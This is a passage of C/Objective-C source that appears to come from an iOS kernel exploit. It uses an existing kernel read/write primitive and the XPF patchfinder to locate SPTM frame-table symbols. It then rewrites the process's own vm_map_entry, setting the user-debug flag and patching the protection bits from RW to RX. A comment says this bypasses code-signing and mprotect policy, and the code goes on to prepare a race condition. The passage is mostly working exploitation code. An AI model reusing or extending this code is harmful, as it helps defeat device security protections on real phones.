        fl_log("krw FTE: bundled sptm.t8160.im4p missing");
        return false;
    }

    // Terminus caches the kernelcache in Apple's IM4P/LZFSE wrapper. XPF's
    // kernel path expects a Mach-O (or its own kcomp IMG4). Detect and
    // decompress the LZFSE "bvx..." stream, and fix the arm64e.x1 cpusubtype
    // (0xC000000C on this 27.2.1 kernelcache) that XPF's slice matcher lacks.
    char tempKCPath[PATH_MAX] = {0};
    int kfd = open(kc.fileSystemRepresentation, O_RDONLY);
    struct stat kst;
    void *kraw = MAP_FAILED;
    if (kfd >= 0 && fstat(kfd, &kst) == 0 && kst.st_size > 32) {
        kraw = mmap(NULL, (size_t)kst.st_size, PROT_READ, MAP_PRIVATE, kfd, 0);
    }
    if (kfd >= 0) close(kfd);
    if (kraw != MAP_FAILED) {
        size_t ksize = (size_t)kst.st_size;
        uint32_t kmagic = 0;
        memcpy(&kmagic, kraw, sizeof(kmagic));
        bool alreadyMacho = (kmagic == MH_MAGIC_64 ||
                             kmagic == FAT_CIGAM || kmagic == FAT_MAGIC);
        const uint8_t *plain = NULL;
        size_t plainSize = 0;
        uint8_t *dst = NULL;
        size_t cap = 0;
        bool compressed = false;
        if (alreadyMacho) {
            plain = (const uint8_t *)kraw;
            plainSize = ksize;
        } else {
            size_t off = 0;
            for (size_t i = 0; i + 4 < ksize && i < 4096; i++) {
                if (memcmp((const uint8_t *)kraw + i, "bvx", 3) == 0) {
                    off = i;
                    break;
                }
            }
            if (off) {
                cap = 512u << 20;
                dst = mmap(NULL, cap, PROT_READ | PROT_WRITE,
                           MAP_PRIVATE | MAP_ANON, -1, 0);
                if (dst != MAP_FAILED) {
                    size_t n = compression_decode_buffer(dst, cap,
                        (const uint8_t *)kraw + off, ksize - off,
                        NULL, COMPRESSION_LZFSE);
                    if (n) {
                        plain = dst;
                        plainSize = n;
                        compressed = true;
                    }
                }
            }
        }

        bool needTemp = compressed;
        bool patchSubtype = false;
        if (plain && plainSize >= 16) {
            uint32_t pmagic = 0;
            memcpy(&pmagic, plain, sizeof(pmagic));
            if (pmagic == MH_MAGIC_64) {
                int32_t cputype = 0, subtype = 0;
                memcpy(&cputype, plain + 4, sizeof(cputype));
                memcpy(&subtype, plain + 8, sizeof(subtype));
                if (cputype == CPU_TYPE_ARM64 &&
                    subtype != CPU_SUBTYPE_ARM64E &&
                    subtype != (int32_t)0xC0000002) {
                    needTemp = true;
                    patchSubtype = true;
                }
            }
        }

        if (needTemp && plain && plainSize > 0) {
            NSString *tmpl = [NSTemporaryDirectory()
                stringByAppendingPathComponent:@"sptm-kc-XXXXXX"];
            char *mkt = strdup(tmpl.fileSystemRepresentation);
            int ofd = mkt ? mkstemp(mkt) : -1;
            bool ok = false;
            if (ofd >= 0) {
                if (patchSubtype && plainSize >= 16) {
                    int32_t subtype = CPU_SUBTYPE_ARM64E;
                    ok = fl_krw_write_all(ofd, plain, 8) &&
                         fl_krw_write_all(ofd, &subtype, sizeof(subtype)) &&
                         fl_krw_write_all(ofd, plain + 12, plainSize - 12);
                } else {
                    ok = fl_krw_write_all(ofd, plain, plainSize);
                }
                close(ofd);
                if (ok) {
                    strlcpy(tempKCPath, mkt, sizeof(tempKCPath));
                    kc = [NSString stringWithUTF8String:tempKCPath];
                    fl_log("krw FTE: prepared kernelcache %zu bytes%s%s",
                           plainSize,
                           compressed ? " (LZFSE decompressed)" : "",
                           patchSubtype ? " (cpusubtype patched)" : "");
                } else {
                    unlink(mkt);
                }
            }
            free(mkt);
        }

        if (dst && dst != MAP_FAILED) munmap(dst, cap);
        munmap(kraw, ksize);
    }

    int rc = xpf_start_with_kernel_path(kc.fileSystemRepresentation,
                                        sptm.fileSystemRepresentation, NULL);
    if (rc != 0) {
        const char *err = xpf_get_error();
        fl_log("krw FTE: xpf start failed rc=%d err=%s kc=%s sptm=%s",
               rc, err ?: "?", kc.UTF8String, sptm.UTF8String);
        if (tempKCPath[0]) unlink(tempKCPath);
        return false;
    }
    uint64_t ftSym = xpf_item_resolve("kernelSymbol.libsptm_frame_table");
    uint64_t vfSym = xpf_item_resolve("kernelSymbol.vm_first_phys");
    uint64_t pvSym = xpf_item_resolve("kernelSymbol.pv_head_table");
    if (!ftSym) ftSym = xpf_item_resolve("libsptm_frame_table");
    if (!vfSym) vfSym = xpf_item_resolve("vm_first_phys");
    const char *xerr = xpf_get_error();
    if (!ftSym || !vfSym) {
        fl_log("krw FTE: xpf symbols missing ft=0x%llx vf=0x%llx err=%s",
               ftSym, vfSym, xerr ?: "none");
        xpf_stop();
        if (tempKCPath[0]) unlink(tempKCPath);
        return false;
    }
    xpf_stop();
    if (tempKCPath[0]) unlink(tempKCPath);
    uint64_t slide = gFLKRW.slide;
    uint64_t rawFt = 0, vf = 0;
    if (!fl_krw_rd64(ftSym + slide, &rawFt) ||
        !fl_krw_rd64(vfSym + slide, &vf)) {
        fl_log("krw FTE: symbol read failed ftSym=0x%llx vfSym=0x%llx "
               "slide=0x%llx", ftSym, vfSym, slide);
        return false;
    }
    // The frame table pointer can be a PAPT aperture alias (0xfffffd...)
    // which must be kept raw; xpaci/sign-extension would destroy it.
    uint64_t ft = fl_is_aperture_addr(rawFt) ? rawFt : fl_norm_ptr(rawFt);
    if (!ft || !vf) {
        fl_log("krw FTE: invalid values rawFt=0x%llx ft=0x%llx vf=0x%llx",
               rawFt, ft, vf);
        return false;
    }
    uint64_t pvTable = 0;
    if (pvSym) {
        uint64_t rawPv = 0;
        if (fl_krw_rd64(pvSym + slide, &rawPv))
            pvTable = fl_norm_ptr(rawPv);
    }
    gFLKRW.frame_table = ft;
    gFLKRW.vm_first_phys = vf;
    gFLKRW.pv_head_table = pvTable;
    gFLKRW.fte_ready = 1;
    gFLKRW.last_file_type = -1;
    fl_log("krw FTE telemetry active: frame_table=0x%llx(raw=0x%llx) "
           "vm_first_phys=0x%llx pv_head_table=0x%llx(sym=0x%llx)",
           ft, rawFt, vf, pvTable, pvSym);
    return true;
}
#else
static bool fl_krw_init_fte(void)
{
    fl_log("krw FTE: disabled in this build (no XPF)");
    return false;
}
#endif

static const char *fl_fte_type_name(uint8_t t)
{
    switch (t) {
    case 0x00: return "SPTM_UNTYPED";
    case 0x02: return "SPTM_DEFAULT";
    case 0x0b: return "XNU_DEFAULT";
    case 0x0c: return "XNU_RO";
    case 0x0d: return "XNU_RO_DBG_RW";
    case 0x0e: return "XNU_USER_EXEC";
    case 0x0f: return "XNU_USER_DEBUG";
    case 0x10: return "XNU_USER_JIT";
    case 0x11: return "XNU_USER_TPRO";
    case 0x12: return "XNU_USER_ROOT_TABLE";
    case 0x13: return "XNU_SHARED_ROOT_TABLE";
    case 0x14: return "XNU_PAGE_TABLE";
    case 0x15: return "XNU_PAGE_TABLE_SHARED";
    case 0x16: return "XNU_PAGE_TABLE_ROZONE";
    case 0x17: return "XNU_PAGE_TABLE_COMMPAGE";
    case 0x18: return "XNU_IOMMU";
    case 0x19: return "XNU_ROZONE";
    case 0x1a: return "XNU_IO";
    case 0x1b: return "XNU_PROTECTED_IO";
    case 0x1c: return "XNU_COPROCESSOR_RO_IO";
    case 0x1d: return "XNU_COMMPAGE_RW";
    case 0x1e: return "XNU_COMMPAGE_RO";
    case 0x1f: return "XNU_COMMPAGE_RX";
    case 0x20: return "XNU_TAG_STORAGE";
    case 0x21: return "XNU_STAGE2_ROOT_TABLE";
    case 0x22: return "XNU_STAGE2_PAGE_TABLE";
    case 0x23: return "XNU_KERNEL_RESTRICTED";
    case 0x24: return "XNU_CPUTRACE_PA_BUFFER";
    case 0x25: return "XNU_CPUTRACE_VA_BUFFER";
    default: return "?";
    }
}

static void fl_fte_log_va(const char *tag, uint64_t va)
{
    if (!gFLKRW.fte_ready) return;
    uint64_t dataPa = 0, leafPa = 0;
    uint8_t type = 0, flags = 0;
    uint32_t lock = 0;
    if (!fl_krw_probe_page_pa(va, &dataPa, &leafPa)) {
        fl_log("krw fte probe %s va=0x%llx pte walk failed", tag, va);
        return;
    }
    if (!fl_krw_fte_read(dataPa, &type, &flags, &lock)) {
        fl_log("krw fte probe %s va=0x%llx pa=0x%llx fte read failed",
               tag, va, dataPa);
        return;
    }
    fl_log("krw fte probe %s va=0x%llx pa=0x%llx type=0x%02x(%s) "
           "flags=0x%02x lock=0x%x",
           tag, va, dataPa, type, fl_fte_type_name(type), flags, lock);
}

static void fl_phase4_fte_probe(void)
{
    if (gFLKRW.active && gFL_DebugMap &&
        atomic_exchange_explicit(&gFL_Phase4FteLogged, 1,
                                 memory_order_relaxed) == 0) {
        fl_fte_log_va("phase4-debug", (uint64_t)gFL_DebugMap);
    }
}

static void fl_krw_probe_retype_paths(void)
{
    if (!gFLKRW.active || !gPageSize) return;
    const size_t pg = gPageSize;

    // 1. MAP_JIT RWX path
    errno = 0;
    uint8_t *jit = mmap(NULL, pg, PROT_READ | PROT_WRITE | PROT_EXEC,
                        MAP_JIT | MAP_PRIVATE | MAP_ANON, -1, 0);
    if (jit != MAP_FAILED) {
        jit[0] = 0x41;
        fl_barrier();
        fl_fte_log_va("jit-initial", (uint64_t)jit);
        (void)mprotect(jit, pg, PROT_NONE);
        (void)mprotect(jit, pg, PROT_READ | PROT_WRITE);
        jit[0] = 0x42;
        fl_barrier();
        fl_fte_log_va("jit-after-rw-write", (uint64_t)jit);
        (void)mprotect(jit, pg, PROT_NONE);
        (void)mprotect(jit, pg, PROT_READ | PROT_WRITE | PROT_EXEC);
        jit[0] = 0x43;
        fl_barrier();
        fl_fte_log_va("jit-after-rwx-write", (uint64_t)jit);
        munmap(jit, pg);
    } else {
        fl_log("retype probe: MAP_JIT failed errno=%d (%s)",
               errno, strerror(errno));
    }

    // 2. MAP_TPRO path (private anonymous, then shared anonymous)
    errno = 0;
    uint8_t *tp = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                       MAP_TPRO | MAP_PRIVATE | MAP_ANON, -1, 0);
    if (tp != MAP_FAILED) {
        tp[0] = 0x51;
        fl_barrier();
        fl_fte_log_va("tpro-private", (uint64_t)tp);
        munmap(tp, pg);
    } else {
        fl_log("retype probe: MAP_TPRO private-ANON failed errno=%d (%s)",
               errno, strerror(errno));
    }
    errno = 0;
    uint8_t *ts = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                       MAP_TPRO | MAP_SHARED | MAP_ANON, -1, 0);
    if (ts != MAP_FAILED) {
        ts[0] = 0x52;
        fl_barrier();
        fl_fte_log_va("tpro-shared", (uint64_t)ts);
        munmap(ts, pg);
    } else {
        fl_log("retype probe: MAP_TPRO SHARED-ANON failed errno=%d (%s)",
               errno, strerror(errno));
    }

    // 3. Copied signed __TEXT page: RX private + shared writable write fault
    NSString *exe = [NSBundle mainBundle].executablePath;
    if (exe.length && gFL_SignedFileOff >= 0) {
        NSString *tmp = [NSTemporaryDirectory()
            stringByAppendingPathComponent:@"sptm-retype-copy"];
        NSFileManager *fm = [NSFileManager defaultManager];
        [fm removeItemAtPath:tmp error:nil];
        NSError *copyErr = nil;
        if ([fm copyItemAtPath:exe toPath:tmp error:&copyErr]) {
            int cfd = open(tmp.fileSystemRepresentation, O_RDWR);
            if (cfd >= 0) {
                uint8_t *rx = mmap(NULL, pg, PROT_READ | PROT_EXEC,
                                   MAP_PRIVATE, cfd, gFL_SignedFileOff);
                if (rx != MAP_FAILED) {
                    volatile uint8_t v = rx[0];
                    (void)v;
                    fl_fte_log_va("copy-rx", (uint64_t)rx);
                } else {
                    fl_log("retype probe: copy RX failed errno=%d (%s)",
                           errno, strerror(errno));
                }
                uint8_t *rw = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                                   MAP_SHARED, cfd, gFL_SignedFileOff);
                if (rw != MAP_FAILED) {
                    volatile uint8_t old = rw[0x100];
                    rw[0x100] = old; // write fault, same byte
                    fl_barrier();
                    fl_fte_log_va("copy-rw-write", (uint64_t)rw);
                } else {
                    fl_log("retype probe: copy shared-RW failed errno=%d (%s)",
                           errno, strerror(errno));
                }
                if (rx != MAP_FAILED) fl_fte_log_va("copy-rx-after", (uint64_t)rx);
                if (rw != MAP_FAILED) munmap(rw, pg);
                if (rx != MAP_FAILED) munmap(rx, pg);
                close(cfd);
            } else {
                fl_log("retype probe: copy O_RDWR failed errno=%d (%s)",
                       errno, strerror(errno));
            }
            [fm removeItemAtPath:tmp error:nil];
        } else {
            fl_log("retype probe: copy exe failed errno=%d (%s)",
                   errno, copyErr ? copyErr.localizedDescription.UTF8String : "?");
        }
    }

    // 4. Anonymous RX mapping + mach_vm_protect(VM_PROT_COPY)
    errno = 0;
    uint8_t *arx = mmap(NULL, pg, PROT_READ | PROT_EXEC,
                        MAP_PRIVATE | MAP_ANON, -1, 0);
    if (arx != MAP_FAILED) {
        volatile uint8_t v = arx[0];
        (void)v;
        fl_barrier();
        fl_fte_log_va("anon-rx", (uint64_t)arx);
        kern_return_t kr = mach_vm_protect(mach_task_self(),
            (mach_vm_address_t)((uintptr_t)arx & ~(uintptr_t)(pg - 1)),
            (mach_vm_size_t)pg, FALSE,
            VM_PROT_READ | VM_PROT_WRITE | VM_PROT_COPY);
        fl_log("retype probe: mach_vm_protect(anon RX, COPY|RW) kr=%d", kr);
        if (kr == KERN_SUCCESS) {
            arx[0] = 0x61; // write fault, should mark/copy debug mapping
            fl_barrier();
            fl_fte_log_va("anon-rx-copy-rw", (uint64_t)arx);
        }
        munmap(arx, pg);
    } else {
        fl_log("retype probe: anon RX mmap failed errno=%d (%s)",
               errno, strerror(errno));
    }

    // 5. File-backed MAP_TPRO (anonymous MAP_TPRO was EINVAL above)
    if (exe.length) {
        int afd = open(exe.fileSystemRepresentation, O_RDONLY);
        if (afd >= 0) {
            errno = 0;
            uint8_t *fp = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                               MAP_TPRO | MAP_PRIVATE, afd, 0);
            if (fp != MAP_FAILED) {
                volatile uint8_t v = fp[0];
                (void)v;
                fl_fte_log_va("tpro-file-private-read", (uint64_t)fp);
                fp[0] = v; // write fault (COW for private)
                fl_barrier();
                fl_fte_log_va("tpro-file-private-write", (uint64_t)fp);
                munmap(fp, pg);
            } else {
                fl_log("retype probe: MAP_TPRO file private failed errno=%d (%s)",
                       errno, strerror(errno));
            }
            close(afd);
        }
    }

    // 6. mach_vm_protect(VM_PROT_COPY) on a signed executable page mapping
    if (exe.length && gFL_SignedFileOff >= 0) {
        int sfd = open(exe.fileSystemRepresentation, O_RDONLY);
        if (sfd >= 0) {
            uint8_t *srx = mmap(NULL, pg, PROT_READ | PROT_EXEC,
                                MAP_PRIVATE, sfd, gFL_SignedFileOff);
            if (srx != MAP_FAILED) {
                volatile uint8_t v = srx[0];
                (void)v;
                fl_barrier();
                fl_fte_log_va("signed-rx-before-copy", (uint64_t)srx);
                kern_return_t kr = mach_vm_protect(mach_task_self(),
                    (mach_vm_address_t)((uintptr_t)srx & ~(uintptr_t)(pg - 1)),
                    (mach_vm_size_t)pg, FALSE,
                    VM_PROT_READ | VM_PROT_WRITE | VM_PROT_COPY);
                fl_log("retype probe: mach_vm_protect(signed RX, COPY|RW) kr=%d", kr);
                if (kr == KERN_SUCCESS) {
                    srx[0] = v;
                    fl_barrier();
                    fl_fte_log_va("signed-rx-after-copy-rw", (uint64_t)srx);
                }
                munmap(srx, pg);
            } else {
                fl_log("retype probe: signed RX mmap failed errno=%d", errno);
            }
            close(sfd);
        }
    }
}

static bool fl_krw_plausible_kptr(uint64_t v)
{
    if (!v) return false;
    if (fl_is_aperture_addr(v)) return true;
    uint64_t normalized = v | 0x0F00000000000000ULL;
    uint64_t canon = fl_sign_extend_ptr(normalized,
        gFLKRW.va_bits ? gFLKRW.va_bits : 42);
    uint64_t top = canon >> 40;
    return top == 0xfffffeULL || top == 0xffffffULL ||
           top == 0xfffffdULL;
}

// Find our own vm_map entry covering va by walking the entry list.
static bool fl_krw_find_map_entry(uint64_t va, uint64_t *entryOut)
{
    if (!gFLKRW.pmap_ready || !gFLKRW.map) return false;
    uint64_t firstRaw = 0;
    if (!fl_krw_rd64(gFLKRW.map + 0x0, &firstRaw)) return false;
    uint64_t cur = fl_norm_ptr(firstRaw);
    if (!fl_krw_plausible_kptr(cur)) return false;
    for (unsigned i = 0; i < 200000; i++) {
        uint64_t start = 0, end = 0, nextRaw = 0;
        if (!fl_krw_rd64(cur + 0x10, &start) ||
            !fl_krw_rd64(cur + 0x18, &end)) return false;
        if (start <= va && va < end && end > start) {
            if (entryOut) *entryOut = cur;
            return true;
        }
        if (!fl_krw_rd64(cur + 0x8, &nextRaw)) return false;
        uint64_t next = fl_norm_ptr(nextRaw);
        if (!next || next == cur || !fl_krw_plausible_kptr(next)) break;
        cur = next;
    }
    return false;
}

// Toggle vme_xnu_user_debug (bit 23 on iOS 27) in our own vm_map entry.
static bool fl_krw_toggle_debug_flag(uint64_t va, bool set,
                                     uint64_t *entryOut,
                                     uint64_t *flagsOut,
                                     uint64_t *oldFlagsOut)
{
    uint64_t entry = 0;
    if (!fl_krw_find_map_entry(va, &entry)) return false;
    uint64_t flags = 0;
    if (!fl_krw_rd64(entry + 0x38, &flags)) return false;
    uint64_t oldFlags = flags;
    if (set)
        flags |= (1ULL << 23);
    else
        flags &= ~(1ULL << 23);
    if (krw_kwritebuf(entry + 0x38, &flags, sizeof(flags)) != KRWStatusOK)
        return false;
    if (entryOut) *entryOut = entry;
    if (flagsOut) *flagsOut = flags;
    if (oldFlagsOut) *oldFlagsOut = oldFlags;
    return true;
}

// Locate the packed `protection` bitfield by diffing a freshly created anon
// RW entry against an anon RX entry, then change our own debug mapping's
// protection from RW (3) to RX (5).  This bypasses the userland mprotect
// max-protection policy check without touching page tables or SPTM state.
static bool fl_krw_patch_entry_prot_rx(uint64_t entry, int *fieldBitOut,
                                       uint64_t *oldWordOut,
                                       uint64_t *newWordOut)
{
    const size_t pg = gPageSize;
    uint8_t *rw = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANON, -1, 0);
    uint8_t *rx = mmap(NULL, pg, PROT_READ | PROT_EXEC,
                       MAP_PRIVATE | MAP_ANON, -1, 0);
    if (rw == MAP_FAILED || rx == MAP_FAILED) {
        fl_log("debug race: anon ref mmap failed rw=%p rx=%p errno=%d",
               rw, rx, errno);
        if (rw != MAP_FAILED) munmap(rw, pg);
        if (rx != MAP_FAILED) munmap(rx, pg);
        return false;
    }
    uint64_t rwEntry = 0, rxEntry = 0, rwWord = 0, rxWord = 0;
    bool ok = fl_krw_find_map_entry((uint64_t)rw, &rwEntry) &&
              fl_krw_find_map_entry((uint64_t)rx, &rxEntry) &&
              fl_krw_rd64(rwEntry + 0x38, &rwWord) &&
              fl_krw_rd64(rxEntry + 0x38, &rxWord);
    fl_log("debug race: prot refs rwEntry=0x%llx rxEntry=0x%llx "
           "rwWord=0x%llx rxWord=0x%llx", rwEntry, rxEntry, rwWord, rxWord);
    bool patched = false;
    if (ok) {
        uint64_t diff = rwWord ^ rxWord;
        int low = diff ? __builtin_ctzll(diff) : -1;
        int p = low - 1;
        bool found = false;
        if (low > 0 && p >= 0 && p + 2 < 64) {
            uint64_t exp = (1ULL << (p + 1)) | (1ULL << (p + 2));
            if (diff == exp && ((rwWord >> p) & 7ULL) == 3 &&
                ((rxWord >> p) & 7ULL) == 5) {
                found = true;
            }
        }
        if (found) {
            uint64_t oldWord = 0;
            if (fl_krw_rd64(entry + 0x38, &oldWord)) {
                uint64_t newWord = (oldWord & ~(7ULL << p)) | (5ULL << p);
                if (krw_kwritebuf(entry + 0x38, &newWord, 8) == KRWStatusOK) {
                    patched = true;
                    if (fieldBitOut) *fieldBitOut = p;
                    if (oldWordOut) *oldWordOut = oldWord;
                    if (newWordOut) *newWordOut = newWord;
                }
            }
        } else {
            fl_log("debug race: prot field detect failed diff=0x%llx low=%d",
                   diff, low);
        }
    }
    munmap(rw, pg);
    munmap(rx, pg);
    return patched;
}

static void fl_krw_probe_debug_retype(void)
{
    if (!gFLKRW.active || !gFLKRW.fte_ready || !gFLKRW.map ||
        !gFLKRW.pmap_ready || !gPageSize) return;
    const size_t pg = gPageSize;
    NSString *path = [NSTemporaryDirectory()
        stringByAppendingPathComponent:@"sptm-debug-page"];
    int fd = open(path.fileSystemRepresentation,
                  O_RDWR | O_CREAT | O_TRUNC, 0600);
    if (fd < 0) {
        fl_log("retype probe: debug temp file open failed errno=%d", errno);
        return;
    }
    uint8_t *buf = calloc(1, pg);
    if (!buf) { close(fd); unlink(path.fileSystemRepresentation); return; }
    for (size_t i = 0; i < pg; i += 4096) buf[i] = (uint8_t)(0xA0 + (i >> 12));
    (void)write(fd, buf, pg);

    uint8_t *a = mmap(NULL, pg, PROT_READ | PROT_WRITE, MAP_PRIVATE, fd, 0);
    if (a == MAP_FAILED) {
        fl_log("retype probe: debug mmap A failed errno=%d", errno);
        free(buf); close(fd); unlink(path.fileSystemRepresentation); return;
    }
    uint64_t entry = 0, newFlags = 0, oldFlags = 0;
    bool toggled = fl_krw_toggle_debug_flag((uint64_t)a, true,
                                            &entry, &newFlags, &oldFlags);
    fl_log("retype probe: vm_map_entry debug toggle=%d va=%p entry=0x%llx "
           "flags 0x%llx -> 0x%llx", toggled ? 1 : 0, a, entry,
           oldFlags, newFlags);
    if (toggled) {
        volatile uint8_t v = a[0];
        (void)v;
        fl_barrier();
        fl_fte_log_va("debug-fault-a", (uint64_t)a);

        ssize_t wr = pwrite(fd, buf, pg, 0);
        int werr = errno;
        fl_log("retype probe: debug pwrite same bytes=%zd errno=%d", wr, werr);

        uint8_t *b = mmap(NULL, pg, PROT_READ, MAP_PRIVATE, fd, 0);
        if (b != MAP_FAILED) {
            volatile uint8_t bv = b[0];
            (void)bv;
            fl_barrier();
            fl_fte_log_va("debug-after-pwrite-b", (uint64_t)b);
            munmap(b, pg);
        }
        volatile uint8_t v2 = a[0];
        (void)v2;
        fl_barrier();
        fl_fte_log_va("debug-refault-a", (uint64_t)a);
    }
    munmap(a, pg);
    free(buf);
    close(fd);
    unlink(path.fileSystemRepresentation);
}

static void fl_krw_probe_debug_rw_type(void)
{
#if SPTM_FL_HAVE_TERMINUS
    if (!gFLKRW.active || !gFLKRW.fte_ready || !gFL_DebugRWMap ||
        !gFL_DebugFd || !gFL_DebugBuf || !gPageSize) {
        fl_log("debug-rw-type probe: skipped");
        return;
    }
    const size_t pg = gPageSize;
    volatile uint8_t v0 = gFL_DebugRWMap[0]; (void)v0;
    fl_barrier();
    fl_fte_log_va("debug-rw-fault0", (uint64_t)gFL_DebugRWMap);

    errno = 0;
    ssize_t wr = pwrite(gFL_DebugFd, gFL_DebugBuf, pg, 0);
    int werr = errno;
    int fs = fsync(gFL_DebugFd);
    fl_log("debug-rw-type probe: pwrite=%zd/%zu errno=%d fsync=%d",
           wr, pg, wr < 0 ? werr : 0, fs);

    uint8_t *ro = mmap(NULL, pg, PROT_READ, MAP_PRIVATE, gFL_DebugFd, 0);
    if (ro != MAP_FAILED) {
        volatile uint8_t x = ro[0]; (void)x;
        fl_barrier();
        fl_fte_log_va("debug-rw-after-pwrite", (uint64_t)ro);
        munmap(ro, pg);
    } else {
        fl_log("debug-rw-type probe: RO mmap failed errno=%d", errno);
    }

    volatile uint8_t v1 = gFL_DebugRWMap[0]; (void)v1;
    fl_barrier();
    fl_fte_log_va("debug-rw-refault", (uint64_t)gFL_DebugRWMap);
#else
    (void)0;
#endif
}

static void fl_krw_probe_signed_pwrite(void)
{
#if SPTM_FL_HAVE_TERMINUS
    if (!gFLKRW.active || !gFLKRW.fte_ready || gFL_SignedFileOff < 0 ||
        !gPageSize || !gFL_ExePath[0]) return;
    const size_t pg = gPageSize;
    const off_t off = gFL_SignedFileOff;
    int fd = open(gFL_ExePath, O_RDWR);
    int oerr = errno;
    fl_log("signed pwrite probe: open O_RDWR=%s errno=%d",
           fd >= 0 ? "ok" : "fail", fd >= 0 ? 0 : oerr);
    if (fd < 0) return;
    uint8_t *rx = mmap(NULL, pg, PROT_READ | PROT_EXEC, MAP_PRIVATE, fd, off);
    if (rx == MAP_FAILED) {
        fl_log("signed pwrite probe: RX mmap failed errno=%d", errno);
        close(fd);
        return;
    }
    volatile uint8_t v = rx[0]; (void)v;
    fl_barrier();
    fl_fte_log_va("signed-pwrite-before", (uint64_t)rx);
    uint8_t saved[256];
    if (pread(fd, saved, sizeof(saved), off) != (ssize_t)sizeof(saved)) {
        fl_log("signed pwrite probe: pread failed errno=%d", errno);
    } else {
        errno = 0;
        ssize_t wr = pwrite(fd, saved, sizeof(saved), off);
        int werr = errno;
        fl_log("signed pwrite probe: pwrite same %zd/%zu errno=%d",
               wr, sizeof(saved), wr < 0 ? werr : 0);
        uint8_t *ro = mmap(NULL, pg, PROT_READ, MAP_PRIVATE, fd, off);
        if (ro != MAP_FAILED) {
            volatile uint8_t x = ro[0]; (void)x;
            fl_barrier();
            fl_fte_log_va("signed-pwrite-after-b", (uint64_t)ro);
            munmap(ro, pg);
        } else {
            fl_log("signed pwrite probe: RO mmap failed errno=%d", errno);
        }
        volatile uint8_t v2 = rx[0]; (void)v2;
        fl_barrier();
        fl_fte_log_va("signed-pwrite-refault-a", (uint64_t)rx);
    }
    munmap(rx, pg);
    close(fd);
#else
    (void)0;
#endif
}

static bool fl_krw_setup_debug_race(void)
{
    if (!gFLKRW.active || !gFLKRW.map ||
        !gFLKRW.pmap_ready || !gPageSize) return false;
    const size_t pg = gPageSize;
    const size_t npages = 256;
    const size_t size = npages * pg;
    NSString *path = [NSTemporaryDirectory()
        stringByAppendingPathComponent:@"sptm-debug-race"];
    int fd = open(path.fileSystemRepresentation,
                  O_RDWR | O_CREAT | O_TRUNC, 0600);
    if (fd < 0) {
        fl_log("debug race: open failed errno=%d", errno);
        return false;
    }
    uint8_t *buf = calloc(1, size);
    if (!buf) { close(fd); unlink(path.fileSystemRepresentation); return false; }
    for (size_t i = 0; i < size; i++) buf[i] = (uint8_t)(0x33 + (i & 0x3F));
    if (write(fd, buf, size) != (ssize_t)size) {
        fl_log("debug race: initial write failed errno=%d", errno);
        free(buf); close(fd); unlink(path.fileSystemRepresentation);
        return false;
    }
    // Non-code-signed file pages cannot be made RX via mmap(PROT_EXEC) or
    // mprotect() (EPERM/EACCES from XNU policy).  Map RW, set
    // vme_xnu_user_debug via KRW, then patch only the protection bitfield in
    // our own vm_map_entry to RX so the fault path enters an RX PTE with
    // frame type XNU_USER_DEBUG (allows RX, unlike stale XNU_DEFAULT).
    uint8_t *map = mmap(NULL, size, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (map == MAP_FAILED) {
        fl_log("debug race: RW mmap failed errno=%d", errno);
        free(buf); close(fd); unlink(path.fileSystemRepresentation);
        return false;
    }
    uint64_t entry = 0, newFlags = 0, oldFlags = 0;
    bool toggled = fl_krw_toggle_debug_flag((uint64_t)map, true,
                                            &entry, &newFlags, &oldFlags);
    fl_log("debug race: map=%p size=%zu entry=0x%llx debugFlag=%d flags "
           "0x%llx->0x%llx", map, size, entry, toggled ? 1 : 0,
           oldFlags, newFlags);
    if (!toggled) {
        munmap(map, size);
        free(buf); close(fd); unlink(path.fileSystemRepresentation);
        return false;
    }
    int protBit = -1;
    uint64_t protOld = 0, protNew = 0;
    bool rxPatched = fl_krw_patch_entry_prot_rx(entry, &protBit,
                                                 &protOld, &protNew);
    fl_log("debug race: RX protection patch=%d bit=%d flags 0x%llx->0x%llx",
           rxPatched ? 1 : 0, protBit, protOld, protNew);
    if (!rxPatched) {
        fl_log("debug race: refusing to race without RX protection");
        munmap(map, size);
        free(buf); close(fd); unlink(path.fileSystemRepresentation);
        return false;
    }
    // Second alias of the same 8 debug file pages with PROT_READ|WRITE and the
    // same vme_xnu_user_debug flag.  Faulting this alias produces an RW PTE on a
    // frame whose SPTM type is XNU_USER_DEBUG (XNU_USER_DEBUG allows user RW
    // mappings).  Do not fault it until Terminus has been deinitialized.
    uint8_t *rwmap = mmap(NULL, size, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (rwmap != MAP_FAILED) {
        uint64_t rwEntry = 0, rwNewFlags = 0, rwOldFlags = 0;
        bool rwToggled = fl_krw_toggle_debug_flag((uint64_t)rwmap, true,
                                                  &rwEntry, &rwNewFlags,
                                                  &rwOldFlags);
        fl_log("debug race: RW map=%p entry=0x%llx debugFlag=%d flags "
               "0x%llx->0x%llx", rwmap, rwEntry, rwToggled ? 1 : 0,
               rwOldFlags, rwNewFlags);
        if (rwToggled) {
            gFL_DebugRWMap = rwmap;
        } else {
            munmap(rwmap, size);
        }
    } else {
        fl_log("debug race: RW map failed errno=%d", errno);
    }
    // Third alias: same file pages, PROT_READ|WRITE, NO vme_xnu_user_debug.
    // Faulting this alias maps the frame as XNU_DEFAULT; it is the GPU buffer
    // VMA while the debug-flagged gFL_DebugRWMap is the CPU refault VMA.
    uint8_t *plain = mmap(NULL, size, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (plain != MAP_FAILED) {
        gFL_DebugPlainMap = plain;
        fl_log("debug race: plain map=%p (no debug flag)", plain);
    } else {
        fl_log("debug race: plain map failed errno=%d", errno);
    }
    gFL_DebugMap = map;
    gFL_DebugBuf = buf;
    gFL_DebugSize = size;
    atomic_store_explicit(&gFL_DebugMagic, *(uint32_t *)buf,
                          memory_order_relaxed);
    gFL_DebugFd = fd;
    strlcpy(gFL_DebugPath, path.fileSystemRepresentation,
            sizeof(gFL_DebugPath));
    // Fault one page and verify the frame is XNU_USER_DEBUG.
    volatile uint8_t v = map[0];
    (void)v;
    fl_barrier();
    fl_fte_log_va("debug-race-initial", (uint64_t)map);
    atomic_store_explicit(&gFL_DebugReady, 1, memory_order_release);
    return true;
}

static void fl_krw_cleanup_debug_race(void)
{
